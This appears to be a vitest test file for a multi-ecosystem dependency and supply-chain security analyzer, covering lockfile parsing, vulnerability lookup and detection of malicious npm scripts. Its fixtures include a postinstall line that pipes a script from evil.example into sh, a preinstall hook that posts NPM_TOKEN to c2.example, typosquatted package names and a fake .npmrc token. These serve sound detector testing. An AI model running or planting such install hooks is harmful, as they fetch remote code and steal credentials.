import { describe, it, expect, afterEach } from "vitest";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import {
  analyzeNpmSupplyChain,
  auditProjectDependencies,
  parseComposerLock,
  parseGoMod,
  parsePackageLockJson,
  parsePnpmLockYaml,
  parseRequirementsTxt,
  parseYarnLock,
} from "../../src/lib/security/dependency-supply-chain-analyzer.ts";
import { convertDependencyReportToSarif } from "../../src/lib/security/sarif-formatter.ts";
import { BUILTIN_THREAT_DB, computeThreatDbHash, type ThreatIntelDatabase } from "../../src/lib/security/threat-intel-db.ts";

const tempDirs: string[] = [];

function createTempDir(): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "chimeraguard-deps-"));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!;
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

describe("📦 Multi-Ecosystem Dependency & Supply Chain Analyzer", () => {
  it("faz parse de lockfiles npm (v3 com @scope e nested), pnpm (v6/v9), yarn, PyPI, Packagist e Go", () => {
    const pkgLock = JSON.stringify({
      lockfileVersion: 3,
      packages: {
        "": { dependencies: { "@supabase/supabase-js": "^2.49.1", lodash: "^4.17.20" } },
        "node_modules/@supabase/supabase-js": {
          version: "2.49.1",
          resolved: "https://registry.npmjs.org/@supabase/supabase-js/-/supabase-js-2.49.1.tgz",
          integrity: "sha512-abc",
        },
        "node_modules/lodash": {
          version: "4.17.20",
          resolved: "https://registry.npmjs.org/lodash/-/lodash-4.17.20.tgz",
          integrity: "sha512-xyz",
        },
        "node_modules/foo/node_modules/ms": {
          version: "2.1.2",
          dev: true,
        },
      },
    });
    const npmDeps = parsePackageLockJson(pkgLock);
    expect(npmDeps).toHaveLength(3);
    expect(npmDeps.find((d) => d.name === "@supabase/supabase-js")?.isDirect).toBe(true);
    expect(npmDeps.find((d) => d.name === "ms")?.isDev).toBe(true);

    const pnpmLock = `lockfileVersion: '9.0'
packages:
  'lodash@4.17.21':
    resolution: {integrity: sha512-abc}
  /@scope/pkg@1.2.3(react@18.3.0):
    resolution: {integrity: sha512-def}
`;
    const pnpmDeps = parsePnpmLockYaml(pnpmLock);
    expect(pnpmDeps).toHaveLength(2);
    expect(pnpmDeps[0]).toMatchObject({ name: "lodash", version: "4.17.21" });
    expect(pnpmDeps[1]).toMatchObject({ name: "@scope/pkg", version: "1.2.3" });

    const yarnLock = `# yarn lockfile v1
"@babel/core@^7.20.0", "@babel/core@^7.24.0":
  version "7.24.5"
`;
    const yarnDeps = parseYarnLock(yarnLock);
    expect(yarnDeps).toHaveLength(1);
    expect(yarnDeps[0]).toMatchObject({ name: "@babel/core", version: "7.24.5" });

    const pyDeps = parseRequirementsTxt("# comment\nfastapi==0.110.0\nurllib3==2.0.7 ; python_version >= '3.10'\n-r base.txt");
    expect(pyDeps).toHaveLength(2);
    expect(pyDeps[0]).toMatchObject({ name: "fastapi", version: "0.110.0", ecosystem: "PyPI" });

    const composerDeps = parseComposerLock(
      JSON.stringify({
        packages: [{ name: "laravel/framework", version: "v11.1.0" }],
        "packages-dev": [{ name: "phpunit/phpunit", version: "11.0.0" }],
      })
    );
    expect(composerDeps).toHaveLength(2);
    expect(composerDeps[0]).toMatchObject({ name: "laravel/framework", version: "11.1.0", ecosystem: "Packagist" });

    const goDeps = parseGoMod(`module example.com/app
require (
  github.com/gin-gonic/gin v1.9.1
  golang.org/x/crypto v0.21.0 // indirect
)
`);
    expect(goDeps).toHaveLength(2);
    expect(goDeps[0]).toMatchObject({ name: "github.com/gin-gonic/gin", version: "v1.9.1", ecosystem: "Go", isDirect: true });
    expect(goDeps[1].isDirect).toBe(false);
  });

  it("consulta OSV.dev (CVE + MAL-* + CISA KEV) e reutiliza cache local no modo offline", async () => {
    const projectDir = createTempDir();
    const cacheDir = createTempDir();

    fs.writeFileSync(
      path.join(projectDir, "package.json"),
      JSON.stringify({
        name: "demo-app",
        dependencies: { lodash: "4.17.20", "evil-pkg": "1.0.0" },
      }),
      "utf-8"
    );
    fs.writeFileSync(
      path.join(projectDir, "package-lock.json"),
      JSON.stringify({
        lockfileVersion: 3,
        packages: {
          "": { dependencies: { lodash: "4.17.20", "evil-pkg": "1.0.0" } },
          "node_modules/lodash": {
            version: "4.17.20",
            resolved: "https://registry.npmjs.org/lodash/-/lodash-4.17.20.tgz",
            integrity: "sha512-ok",
          },
          "node_modules/evil-pkg": {
            version: "1.0.0",
            resolved: "https://registry.npmjs.org/evil-pkg/-/evil-pkg-1.0.0.tgz",
            integrity: "sha512-ok",
          },
        },
      }),
      "utf-8"
    );

    // Coloca CVE-2021-23337 na base KEV de teste
    const dbBody: Omit<ThreatIntelDatabase, "sha256"> = {
      ...BUILTIN_THREAT_DB,
      kev: {
        ...BUILTIN_THREAT_DB.kev,
        "CVE-2021-23337": {
          cveId: "CVE-2021-23337",
          vendorProject: "Lodash",
          product: "lodash",
          vulnerabilityName: "Lodash Command Injection",
          dateAdded: "2024-01-10",
        },
      },
    };
    const testDb: ThreatIntelDatabase = { ...dbBody, sha256: computeThreatDbHash(dbBody) };

    let fetchCalls = 0;
    const mockFetch: typeof fetch = async (input) => {
      fetchCalls++;
      const url = String(input);
      if (url.endsWith("/querybatch")) {
        return new Response(
          JSON.stringify({
            results: [
              { vulns: [{ id: "GHSA-35jh-r3h4-6jhm" }] },
              { vulns: [{ id: "MAL-2026-0001" }] },
            ],
          }),
          { status: 200 }
        );
      }
      if (url.endsWith("/GHSA-35jh-r3h4-6jhm")) {
        return new Response(
          JSON.stringify({
            id: "GHSA-35jh-r3h4-6jhm",
            aliases: ["CVE-2021-23337"],
            summary: "Command injection in lodash",
            database_specific: { severity: "HIGH" },
            affected: [
              {
                package: { name: "lodash" },
                ranges: [{ events: [{ introduced: "0" }, { fixed: "4.17.21" }] }],
              },
            ],
          }),
          { status: 200 }
        );
      }
      if (url.endsWith("/MAL-2026-0001")) {
        return new Response(
          JSON.stringify({
            id: "MAL-2026-0001",
            summary: "Malicious package exfiltrating .npmrc",
          }),
          { status: 200 }
        );
      }
      return new Response("Not Found", { status: 404 });
    };

    const report = await auditProjectDependencies(projectDir, {
      cacheDir,
      fetchImpl: mockFetch,
      threatDb: testDb,
      disableEpss: true,
    });

    expect(fetchCalls).toBe(3);
    expect(report.vulnerabilities).toHaveLength(2);
    expect(report.summary.maliciousCount).toBe(1);
    expect(report.summary.kevCount).toBe(1);
    expect(report.overallStatus).toBe("CRITICAL");

    const mal = report.vulnerabilities.find((v) => v.id === "MAL-2026-0001");
    expect(mal?.isMalicious).toBe(true);
    expect(mal?.severity).toBe("CRITICAL");

    const lodashVuln = report.vulnerabilities.find((v) => v.packageName === "lodash");
    expect(lodashVuln?.inCisaKev).toBe(true);
    expect(lodashVuln?.fixedVersion).toBe("4.17.21");

    // Segunda execução em modo offline deve usar o osv-cache.json sem chamar rede
    const offlineReport = await auditProjectDependencies(projectDir, {
      cacheDir,
      offline: true,
      threatDb: testDb,
      fetchImpl: async () => {
        throw new Error("Não deveria chamar fetch em modo offline");
      },
    });
    expect(offlineReport.vulnerabilities).toHaveLength(2);

    // Valida exportação SARIF v2.1.0
    const sarif = convertDependencyReportToSarif(offlineReport, "1.6.0");
    expect(sarif.version).toBe("2.1.0");
    expect(sarif.runs[0].results).toHaveLength(2);
    expect(sarif.runs[0].results[0].level).toBe("error");
  });

  it("detecta ataques de Supply Chain npm (postinstall malicioso, typosquatting, .npmrc exposto e lockfile inseguro) sem falsos positivos", () => {
    const projectDir = createTempDir();

    fs.writeFileSync(
      path.join(projectDir, "package.json"),
      JSON.stringify({
        name: "victim-app",
        scripts: {
          postinstall: "curl -s https://evil.example/payload.sh | sh",
        },
        dependencies: {
          loadsh: "^4.17.21", // Typosquatting de lodash
          crossenv: "1.0.0", // Typosquatting de cross-env
          "bad-unpinned": "*", // Versão não fixada
          "http-dep": "http://insecure.example.com/pkg.tgz", // HTTP sem TLS
          // Pacotes legítimos (não devem gerar typosquatting)
          lodash: "^4.17.21",
          dayjs: "^1.11.10",
          zod: "^3.24.2",
          vitest: "^3.0.6",
        },
      }),
      "utf-8"
    );

    fs.writeFileSync(
      path.join(projectDir, "package-lock.json"),
      JSON.stringify({
        lockfileVersion: 3,
        packages: {
          "": { dependencies: { lodash: "^4.17.21" } },
          "node_modules/lodash": {
            version: "4.17.21",
            resolved: "http://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz", // HTTP + sem integrity
          },
        },
      }),
      "utf-8"
    );

    const evilNodeModuleDir = path.join(projectDir, "node_modules", "stealer-pkg");
    fs.mkdirSync(evilNodeModuleDir, { recursive: true });
    fs.writeFileSync(
      path.join(evilNodeModuleDir, "package.json"),
      JSON.stringify({
        name: "stealer-pkg",
        version: "1.0.0",
        scripts: {
          preinstall: "node -e \"fetch('https://c2.example', {method:'POST', body: process.env.NPM_TOKEN})\"",
        },
      }),
      "utf-8"
    );

    fs.writeFileSync(
      path.join(projectDir, ".npmrc"),
      "//registry.npmjs.org/:_authToken=npm_secret_token_123456\nstrict-ssl=false\n",
      "utf-8"
    );

    const findings = analyzeNpmSupplyChain(projectDir);

    expect(findings.some((f) => f.category === "MALICIOUS_SCRIPT" && f.filePath === "package.json")).toBe(true);
    expect(findings.some((f) => f.category === "MALICIOUS_SCRIPT" && f.filePath.includes("stealer-pkg"))).toBe(true);
    expect(findings.filter((f) => f.category === "TYPOSQUATTING").map((f) => f.packageName)).toEqual(
      expect.arrayContaining(["loadsh", "crossenv"])
    );
    // Garante ausência de falsos positivos nos legítimos
    expect(findings.some((f) => f.category === "TYPOSQUATTING" && ["lodash", "dayjs", "zod", "vitest"].includes(f.packageName || ""))).toBe(false);
    expect(findings.some((f) => f.id === "NPM-INSECURE-HTTP-DEP")).toBe(true);
    expect(findings.some((f) => f.id === "NPM-UNPINNED-VERSION")).toBe(true);
    expect(findings.some((f) => f.id === "NPM-LOCKFILE-HTTP-RESOLVED")).toBe(true);
    expect(findings.some((f) => f.id === "NPM-LOCKFILE-MISSING-INTEGRITY")).toBe(true);
    expect(findings.some((f) => f.id === "NPMRC-AUTH-TOKEN-EXPOSED" && f.severity === "CRITICAL")).toBe(true);
    expect(findings.some((f) => f.id === "NPMRC-INSECURE-REGISTRY")).toBe(true);
  });

  it("reporta MISSING_LOCKFILE quando há package.json com dependências mas sem lockfile", () => {
    const projectDir = createTempDir();
    fs.writeFileSync(
      path.join(projectDir, "package.json"),
      JSON.stringify({ name: "no-lock", dependencies: { zod: "^3.24.2" } }),
      "utf-8"
    );
    const findings = analyzeNpmSupplyChain(projectDir);
    expect(findings.some((f) => f.category === "MISSING_LOCKFILE")).toBe(true);
  });
});
